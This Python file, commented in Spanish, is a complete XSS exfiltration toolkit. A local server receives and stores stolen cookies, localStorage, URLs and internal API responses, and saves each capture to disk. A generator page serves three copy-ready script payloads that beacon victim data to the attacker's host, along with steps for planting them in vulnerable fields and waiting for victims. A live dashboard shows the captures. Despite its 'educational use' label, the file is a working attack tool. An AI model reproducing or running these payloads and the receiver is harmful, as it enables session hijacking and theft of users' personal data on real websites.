"""
xss_receptor.py — Receptor XSS para capturar datos exfiltrados
Captura cookies, localStorage, y datos de sesión robados via XSS.

USO EDUCATIVO — Demostración de seguridad en entornos controlados.

Uso:
    python xss_receptor.py [--port 4444] [--output captured/]

El receptor sirve:
    /c          → endpoint de captura (GET, recibe ?c= o ?d= en query params)
    /k          → página de prueba con el payload XSS listo para copiar
    /           → dashboard con todas las capturas en tiempo real
"""

import http.server
import json
import base64
import ssl
import argparse
import os
from datetime import datetime
from pathlib import Path
from urllib.parse import urlparse, parse_qs

# ═══════════════════════════════════════════════════════════════
# Configuración
# ═══════════════════════════════════════════════════════════════

DEFAULT_PORT = 4444
OUTPUT_DIR = Path("captured")

# Colores ANSI
R = "\033[91m"; Y = "\033[93m"; G = "\033[92m"; C = "\033[96m"
B = "\033[1m"; GR = "\033[90m"; X = "\033[0m"

# Almacén de capturas en memoria
capturas = []

# ═══════════════════════════════════════════════════════════════
# Payloads XSS
# ═══════════════════════════════════════════════════════════════

def payload_cookie_only(host: str, port: int) -> str:
    """Payload mínimo: roba document.cookie"""
    return (
        f'<script>new Image().src="https://{host}:{port}/c?c="+'
        f'encodeURIComponent(document.cookie);</script>'
    )

def payload_full(host: str, port: int) -> str:
    """Payload completo: roba cookies + localStorage + URL + timestamp"""
    js = f"""<script>
var d={{cookie:document.cookie,ls:{{}},url:location.href,ua:navigator.userAgent}};
for(var i=0;i<localStorage.length;i++){{var k=localStorage.key(i);d.ls[k]=localStorage.getItem(k);}}
new Image().src="https://{host}:{port}/c?d="+encodeURIComponent(btoa(JSON.stringify(d)));
</script>"""
    return js

def payload_fetch_api(host: str, port: int, endpoints: list = None) -> str:
    """Payload avanzado: roba datos de APIs internas usando la sesión de la víctima"""
    if not endpoints:
        endpoints = [
            "/api/v4/me/profile",
            "/api/v4/me/settings",
        ]
    endpoints_js = json.dumps(endpoints)
    js = f"""<script>
var eps={endpoints_js};
var d={{cookie:document.cookie,apis:{{}},url:location.href}};
eps.forEach(function(e){{fetch(e).then(function(r){{return r.text();}}).then(function(t){{d.apis[e]=t;
new Image().src="https://{host}:{port}/c?d="+encodeURIComponent(btoa(JSON.stringify(d)));
}}).catch(function(){{}});}});
</script>"""
    return js


# ═══════════════════════════════════════════════════════════════
# Página de prueba (GET /k)
# ═══════════════════════════════════════════════════════════════

KICK_PAGE = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>XSS Payload Generator</title>
<style>
body {{background:#0a0a0a;color:#eee;font-family:monospace;padding:40px;max-width:900px;margin:0 auto;}}
h1 {{color:#ff4444;border-bottom:1px solid #333;padding-bottom:10px;}}
h2 {{color:#ff8c00;margin-top:30px;}}
.payload {{background:#111;border:1px solid #333;padding:15px;margin:10px 0;border-radius:4px;word-break:break-all;cursor:pointer;position:relative;}}
.payload:hover {{border-color:#ff4444;}}
.payload::after {{content:"[clic para copiar]";position:absolute;top:5px;right:10px;color:#666;font-size:11px;}}
.copy-msg {{color:#4caf50;font-size:12px;opacity:0;transition:opacity 0.3s;}}
.info {{background:#1a1a2e;border-left:3px solid #29b6f6;padding:10px;margin:10px 0;font-size:13px;}}
.warning {{background:#2a1a00;border-left:3px solid #ff8c00;padding:10px;margin:10px 0;font-size:13px;}}
input {{background:#111;border:1px solid #333;color:#eee;padding:8px;margin:5px;width:200px;}}
button {{background:#ff4444;color:#fff;border:none;padding:8px 20px;cursor:pointer;border-radius:3px;}}
button:hover {{background:#cc3333;}}
#captures {{margin-top:20px;}}
.cap {{background:#111;border:1px solid #333;padding:8px;margin:5px 0;border-radius:3px;font-size:12px;}}
.cap b {{color:#ff4444;}}
</style></head><body>
<h1>XSS Payload Generator</h1>
<div class="warning">
<b>USO EDUCATIVO UNICAMENTE</b> — No usar contra sistemas sin autorización.
</div>

<h2>1. Configura el destino</h2>
<div class="info">
IP del receptor (tu máquina): <input id="host" value="{host}" placeholder="Tu IP">
Puerto: <input id="port" value="{port}" placeholder="4444" size="6">
<button onclick="updatePayloads()">Actualizar</button>
</div>

<h2>2. Elige el payload</h2>

<h3>A) Cookie only — mínimo, sigiloso</h3>
<p>Roba <code>document.cookie</code>. Solo cookies sin HttpOnly.</p>
<div class="payload" id="p-cookie" onclick="copy(this)">{p_cookie}</div>

<h3>B) Full — cookies + localStorage + contexto</h3>
<p>Roba cookies, localStorage, URL y user-agent. Más datos pero más grande.</p>
<div class="payload" id="p-full" onclick="copy(this)">{p_full}</div>

<h3>C) Fetch API — roba datos de endpoints internos</h3>
<p>Usa <code>fetch()</code> para llamar a APIs internas con la sesión de la víctima. El máximo de datos.</p>
<div class="payload" id="p-fetch" onclick="copy(this)">{p_fetch}</div>

<h2>3. Cómo inyectar</h2>
<div class="info">
<ol>
<li>Copia uno de los payloads de arriba</li>
<li>Pégalo en el campo vulnerable (bio, nombre, mensaje de chat)</li>
<li>Guarda el perfil / envía el mensaje</li>
<li>Espera a que la víctima vea tu contenido</li>
<li>Los datos llegan al dashboard de abajo</li>
</ol>
</div>

<h2>4. Capturas en tiempo real</h2>
<div id="captures"><span style="color:#666">Esperando datos...</span></div>

<script>
function copy(el) {{
 navigator.clipboard.writeText(el.innerText.replace("[clic para copiar]","").trim());
 el.style.borderColor="#4caf50";
 setTimeout(function(){{el.style.borderColor="#333";}},1000);
}}
function updatePayloads() {{
 var h=document.getElementById("host").value;
 var p=document.getElementById("port").value;
 fetch("/k?host="+h+"&port="+p).then(function(r){{return r.text();}}).then(function(t){{location.reload();}});
}}
function poll() {{
 fetch("/api/captures").then(function(r){{return r.json();}}).then(function(data){{\n  var html="";
  data.forEach(function(c){{\n   html+="<div class=\\"cap\\"><b>"+c.time+"</b> | "+c.type+" | "+c.preview+"</div>";
  }});
  if(html)document.getElementById("captures").innerHTML=html;
 }});
}}
setInterval(poll,2000);
</script>
</body></html>"""


# ═══════════════════════════════════════════════════════════════
# Dashboard (GET /)
# ═══════════════════════════════════════════════════════════════

DASHBOARD = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>XSS Receptor — Dashboard</title>
<style>
body {{background:#0a0a0a;color:#eee;font-family:monospace;padding:20px;}}
h1 {{color:#ff4444;}}
.cap {{background:#111;border:1px solid #333;padding:12px;margin:8px 0;border-radius:4px;}}
.cap b {{color:#ff4444;}}
.cap .meta {{color:#666;font-size:11px;}}
.cap .data {{background:#0a0a0a;padding:8px;margin-top:8px;border-left:2px solid #ff8c00;font-size:12px;white-space:pre-wrap;word-break:break-all;}}
#empty {{color:#666;text-align:center;padding:40px;}}
</style></head><body>
<h1>XSS Receptor — Dashboard</h1>
<div id="empty">Esperando datos...</div>
<script>
function poll() {{
 fetch("/api/captures").then(function(r){{return r.json();}}).then(function(data){{
  if(!data.length)return;
  var html="";
  data.reverse().forEach(function(c){{
   html+="<div class=\\"cap\\"><b>"+c.time+"</b> <span class=\\"meta\\">"+c.type+"</span><div class=\\"data\\">"+c.data+"</div></div>";
  }});
  document.getElementById("empty").innerHTML=html;
 }});
}}
setInterval(poll,1000);
</script>
</body></html>"""


class XSSHandler(http.server.BaseHTTPRequestHandler):
    """Handler HTTP que captura datos exfiltrados via XSS"""

    def log_message(self, format, *args):
        """Silenciar logs por defecto"""
        pass

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        params = parse_qs(parsed.query)

        # ── Dashboard ──
        if path == "/":
            self._send_html(DASHBOARD)

        # ── API de capturas ──
        elif path == "/api/captures":
            self._send_json(capturas)

        # ── Endpoint de captura /c ──
        elif path == "/c":
            self._handle_capture(params)

        # ── Página de payloads /k ──
        elif path == "/k":
            host = params.get("host", [self.headers.get("Host", "localhost").split(":")[0]])[0]
            port = params.get("port", [str(self.server.server_port)])[0]
            self._send_kick_page(host, int(port))

        else:
            self._send_text("404", 404)

    def do_POST(self):
        """Capturar datos enviados por POST"""
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length).decode("utf-8", errors="replace")
        self._store_capture("POST", body, {})
        self._send_text("OK")

    def _handle_capture(self, params):
        """Procesar captura via GET /c?c= o /c?d= """
        source_ip = self.client_address[0]
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        # Cookie simple: /c?c=cookie_data
        if "c" in params:
            raw = params["c"][0]
            self._store_capture("cookie", raw, {"ip": source_ip, "time": now})

        # Datos completos: /c?d=base64_encoded_json
        elif "d" in params:
            raw = params["d"][0]
            try:
                decoded = base64.b64decode(raw).decode("utf-8", errors="replace")
                data = json.loads(decoded)
                self._store_capture("full", decoded, {"ip": source_ip, "time": now, "parsed": data})
            except Exception:
                self._store_capture("full_b64", raw, {"ip": source_ip, "time": now})

        # Imagen vacía (para payloads con new Image().src)
        self._send_pixel()

    def _store_capture(self, tipo, data, meta):
        """Guardar captura en memoria y en disco"""
        entry = {
            "type": tipo,
            "data": data,
            "ip": meta.get("ip", "?"),
            "time": meta.get("time", datetime.now().strftime("%Y-%m-%d %H:%M:%S")),
            "preview": data[:120] if isinstance(data, str) else str(data)[:120],
        }
        capturas.append(entry)

        # Guardar en disco
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        outfile = OUTPUT_DIR / f"{ts}_{tipo}_{entry['ip']}.json"
        outfile.parent.mkdir(parents=True, exist_ok=True)
        with open(outfile, "w", encoding="utf-8") as f:
            json.dump(entry, f, indent=2, ensure_ascii=False)

        # Imprimir en consola
        print(f"\n{R}{B}[CAPTURA]{X} {Y}{tipo}{X} desde {C}{entry['ip']}{X} @ {entry['time']}")
        if tipo == "cookie":
            print(f"  {G}Cookies:{X} {data[:200]}")
        elif tipo == "full":
            print(f"  {G}Datos completos:{X}")
            parsed = meta.get("parsed", {})
            if "cookie" in parsed:
                print(f"    Cookies: {parsed['cookie'][:200]}")
            if "ls" in parsed:
                print(f"    localStorage: {len(parsed['ls'])} clave(s)")
            if "url" in parsed:
                print(f"    URL: {parsed['url'][:100]}")
            if "apis" in parsed:
                print(f"    APIs: {list(parsed['apis'].keys())}")
        print(f"  {GR}Guardado: {outfile}{X}")

    def _send_pixel(self):
        """Enviar GIF transparente 1x1 (para payloads con Image)"""
        pixel = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(pixel)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(pixel)

    def _send_html(self, html):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(html.encode("utf-8"))

    def _send_json(self, data):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(json.dumps(data, ensure_ascii=False).encode("utf-8"))

    def _send_text(self, text, code=200):
        self.send_response(code)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(text.encode("utf-8"))

    def _send_kick_page(self, host, port):
        """Generar la página /k con payloads personalizados"""
        p_cookie = payload_cookie_only(host, port)
        p_full = payload_full(host, port)
        p_fetch = payload_fetch_api(host, port)
        html = KICK_PAGE.format(
            host=host, port=port,
            p_cookie=html_escape(p_cookie),
            p_full=html_escape(p_full),
            p_fetch=html_escape(p_fetch),
        )
        self._send_html(html)


def html_escape(s):
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")


def main():
    global OUTPUT_DIR

    parser = argparse.ArgumentParser(
        description="XSS Receptor — Captura datos exfiltrados via XSS (USO EDUCATIVO)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  python xss_receptor.py                    # Escucha en puerto 4444
  python xss_receptor.py --port 8443       # Puerto personalizado
  python xss_receptor.py --output ./cap    # Directorio personalizado

Payloads disponibles en http://localhost:PORT/k
Dashboard en http://localhost:PORT/
        """,
    )
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help=f"Puerto (default: {DEFAULT_PORT})")
    parser.add_argument("--output", type=str, default=str(OUTPUT_DIR), help="Directorio para guardar capturas")
    args = parser.parse_args()

    OUTPUT_DIR = Path(args.output)
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)

    print(f"\n{R}{B}╔══════════════════════════════════════════╗{X}")
    print(f"{R}{B}║     XSS RECEPTOR — USO EDUCATIVO        ║{X}")
    print(f"{R}{B}╚══════════════════════════════════════════╝{X}")
    print(f"\n  {G}Escuchando en:{X}  http://0.0.0.0:{args.port}")
    print(f"  {G}Dashboard:{X}      http://localhost:{args.port}/")
    print(f"  {G}Payloads:{X}       http://localhost:{args.port}/k")
    print(f"  {G}Capturas:{X}       {OUTPUT_DIR}/")
    print(f"\n  {Y}Payloads:{X}")
    print(f"    /c?c=COOKIE   → captura cookie simple")
    print(f"    /c?d=BASE64   → captura datos completos (cookies + localStorage + APIs)")
    print(f"\n  {GR}Esperando conexiones...{X}\n")

    server = http.server.HTTPServer(("0.0.0.0", args.port), XSSHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print(f"\n\n{Y}Receptor detenido.{X} {len(capturas)} capturas recibidas.")
        server.server_close()


if __name__ == "__main__":
    main()